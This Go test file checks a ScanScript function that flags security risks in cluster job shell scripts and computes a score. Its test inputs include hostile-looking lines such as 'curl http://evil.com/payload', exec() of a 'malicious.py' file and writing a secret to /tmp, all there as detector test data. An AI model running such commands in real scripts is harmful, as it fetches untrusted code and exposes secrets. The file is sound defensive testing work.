package intelligence

import (
	"strings"
	"testing"
)

func TestScanScript_CleanScript(t *testing.T) {
	script := `#!/bin/bash
#SBATCH --job-name=training
#SBATCH --nodes=2
#SBATCH --gres=gpu:4

source /opt/conda/etc/profile.d/conda.sh
conda activate myenv

python train.py --epochs 100 --batch-size 32
`
	scan := ScanScript(script)
	if scan.Score != 100 {
		t.Errorf("expected score 100 for clean script, got %d", scan.Score)
	}
	if len(scan.Findings) != 0 {
		t.Errorf("expected 0 findings for clean script, got %d:", len(scan.Findings))
		for _, f := range scan.Findings {
			t.Errorf("  [%s] %s (line %d): %s", f.Severity, f.Category, f.Line, f.Evidence)
		}
	}
	if scan.Summary != "No security issues detected" {
		t.Errorf("unexpected summary: %s", scan.Summary)
	}
}

func TestScanScript_AWSKey(t *testing.T) {
	script := `#!/bin/bash
export AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
python train.py
`
	scan := ScanScript(script)
	if len(scan.Findings) == 0 {
		t.Fatal("expected at least one finding for AWS key")
	}

	found := false
	for _, f := range scan.Findings {
		if f.Severity == SeverityCritical && f.Category == "hardcoded-credentials" {
			found = true
			if f.Line != 2 {
				t.Errorf("expected AWS key finding on line 2, got %d", f.Line)
			}
			if !strings.Contains(f.Evidence, "AKIA") {
				t.Errorf("evidence should contain AWS key prefix, got: %s", f.Evidence)
			}
			break
		}
	}
	if !found {
		t.Error("expected a critical hardcoded-credentials finding for AWS key")
	}
}

func TestScanScript_UnpinnedPip(t *testing.T) {
	script := `#!/bin/bash
pip install torch
`
	scan := ScanScript(script)
	if len(scan.Findings) == 0 {
		t.Fatal("expected finding for unpinned pip install")
	}

	found := false
	for _, f := range scan.Findings {
		if f.Severity == SeverityHigh && f.Category == "unsafe-pip-install" {
			found = true
			if !strings.Contains(f.Description, "without version pinning") {
				t.Errorf("unexpected description: %s", f.Description)
			}
			break
		}
	}
	if !found {
		t.Error("expected a high unsafe-pip-install finding")
	}
}

func TestScanScript_PinnedPip_NotFlagged(t *testing.T) {
	script := `#!/bin/bash
pip install torch==2.0.0
`
	scan := ScanScript(script)
	for _, f := range scan.Findings {
		if f.Category == "unsafe-pip-install" {
			t.Errorf("pinned pip install should not be flagged, got: %s", f.Description)
		}
	}
}

func TestScanScript_Sudo(t *testing.T) {
	script := `#!/bin/bash
sudo apt-get install -y libcuda1
python train.py
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Severity == SeverityHigh && f.Category == "privilege-escalation" {
			found = true
			if f.Line != 2 {
				t.Errorf("expected sudo finding on line 2, got %d", f.Line)
			}
			break
		}
	}
	if !found {
		t.Error("expected a high privilege-escalation finding for sudo")
	}
}

func TestScanScript_Eval(t *testing.T) {
	script := `#!/bin/bash
eval "$DYNAMIC_COMMAND"
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Severity == SeverityMedium && f.Category == "code-injection" {
			found = true
			break
		}
	}
	if !found {
		t.Error("expected a medium code-injection finding for eval")
	}
}

func TestScanScript_CurlHTTP(t *testing.T) {
	script := `#!/bin/bash
curl http://example.com/data.tar.gz -o data.tar.gz
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Severity == SeverityMedium && f.Category == "data-exposure" {
			found = true
			break
		}
	}
	if !found {
		t.Error("expected a medium data-exposure finding for curl http://")
	}
}

func TestScanScript_MultipleIssues_ScoreCalculation(t *testing.T) {
	script := `#!/bin/bash
export AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
sudo apt-get update
pip install torch
eval "$CMD"
curl http://evil.com/payload
conda install numpy
`
	scan := ScanScript(script)

	// Expected deductions:
	// AWS key: -25 (critical)
	// sudo: -15 (high)
	// pip unpinned: -15 (high)
	// eval: -10 (medium)
	// curl http: -10 (medium)
	// conda no channel: -5 (low)
	// Total: 100 - 80 = 20
	expected := 20
	if scan.Score != expected {
		t.Errorf("expected score %d, got %d", expected, scan.Score)
		for _, f := range scan.Findings {
			t.Logf("  [%s] %s: %s (line %d)", f.Severity, f.Category, f.Description, f.Line)
		}
	}
}

func TestScanScript_CommentPassword_NotFlagged(t *testing.T) {
	script := `#!/bin/bash
# password = 'not_a_real_password'
# Set the password variable from the environment
echo "ready"
`
	scan := ScanScript(script)
	for _, f := range scan.Findings {
		if f.Category == "hardcoded-credentials" && strings.Contains(f.Description, "password") {
			t.Errorf("comment with password should not be flagged, got: [%s] %s (line %d)",
				f.Severity, f.Description, f.Line)
		}
	}
}

func TestScanScript_PrivateKey(t *testing.T) {
	script := `#!/bin/bash
echo "-----BEGIN RSA PRIVATE KEY-----" > /tmp/key.pem
python train.py
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Severity == SeverityCritical && strings.Contains(f.Description, "Private key") {
			found = true
			break
		}
	}
	if !found {
		t.Error("expected a critical finding for embedded private key")
	}
}

func TestScanScript_PipTrustedHost(t *testing.T) {
	script := `#!/bin/bash
pip install --trusted-host pypi.internal.com torch
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Category == "unsafe-pip-install" && strings.Contains(f.Description, "--trusted-host") {
			found = true
			break
		}
	}
	if !found {
		t.Error("expected finding for pip --trusted-host")
	}
}

func TestScanScript_CurlInsecure(t *testing.T) {
	script := `#!/bin/bash
curl --insecure https://example.com/data
curl -k https://internal.com/model
`
	scan := ScanScript(script)
	count := 0
	for _, f := range scan.Findings {
		if f.Category == "data-exposure" && strings.Contains(f.Description, "insecure") {
			count++
		}
	}
	if count != 2 {
		t.Errorf("expected 2 curl insecure findings, got %d", count)
	}
}

func TestScanScript_Chmod777(t *testing.T) {
	script := `#!/bin/bash
chmod 777 /data/shared
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Severity == SeverityHigh && strings.Contains(f.Description, "chmod 777") {
			found = true
			break
		}
	}
	if !found {
		t.Error("expected finding for chmod 777")
	}
}

func TestScanScript_SubprocessShellTrue(t *testing.T) {
	script := `#!/bin/bash
python -c "import subprocess; subprocess.call('ls', shell=True)"
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Category == "code-injection" && strings.Contains(f.Description, "subprocess") {
			found = true
			break
		}
	}
	if !found {
		t.Error("expected finding for subprocess.call with shell=True")
	}
}

func TestScanScript_TmpSensitiveFile(t *testing.T) {
	script := `#!/bin/bash
echo "$SECRET" > /tmp/password_cache
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Category == "data-exposure" && strings.Contains(f.Description, "/tmp") {
			found = true
			break
		}
	}
	if !found {
		t.Error("expected finding for writing sensitive data to /tmp")
	}
}

func TestScanScript_NPMInstall(t *testing.T) {
	script := `#!/bin/bash
npm install express
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Severity == SeverityLow && f.Category == "dependency-risk" {
			found = true
			break
		}
	}
	if !found {
		t.Error("expected low dependency-risk finding for npm install")
	}
}

func TestScanScript_RequirementsNoHash(t *testing.T) {
	script := `#!/bin/bash
pip install -r requirements.txt
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Severity == SeverityLow && strings.Contains(f.Description, "hash checking") {
			found = true
			break
		}
	}
	if !found {
		t.Error("expected finding for requirements.txt without hash checking")
	}
}

func TestScanScript_ScoreFloorsAtZero(t *testing.T) {
	// Five critical findings = -125, should floor at 0.
	script := `#!/bin/bash
export KEY1=AKIAIOSFODNN7EXAMPLE1
export KEY2=AKIAIOSFODNN7EXAMPLE2
export KEY3=AKIAIOSFODNN7EXAMPLE3
export KEY4=AKIAIOSFODNN7EXAMPLE4
export KEY5=AKIAIOSFODNN7EXAMPLE5
`
	scan := ScanScript(script)
	if scan.Score != 0 {
		t.Errorf("expected score floored at 0, got %d", scan.Score)
	}
}

func TestScanScript_EvidenceTruncation(t *testing.T) {
	longLine := "pip install " + strings.Repeat("a", 200)
	script := "#!/bin/bash\n" + longLine
	scan := ScanScript(script)
	for _, f := range scan.Findings {
		if len(f.Evidence) > 80 {
			t.Errorf("evidence should be truncated to 80 chars, got %d: %s", len(f.Evidence), f.Evidence)
		}
	}
}

func TestScanScript_ExecPython(t *testing.T) {
	script := `#!/bin/bash
python -c "exec(open('malicious.py').read())"
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Category == "code-injection" && strings.Contains(f.Description, "exec()") {
			found = true
			break
		}
	}
	if !found {
		t.Error("expected finding for exec()")
	}
}

func TestScanScript_UserRoot(t *testing.T) {
	script := `#!/bin/bash
# Dockerfile snippet reference
USER root
RUN apt-get update
`
	scan := ScanScript(script)
	found := false
	for _, f := range scan.Findings {
		if f.Category == "privilege-escalation" && strings.Contains(f.Description, "root") {
			found = true
			break
		}
	}
	if !found {
		t.Error("expected finding for USER root")
	}
}
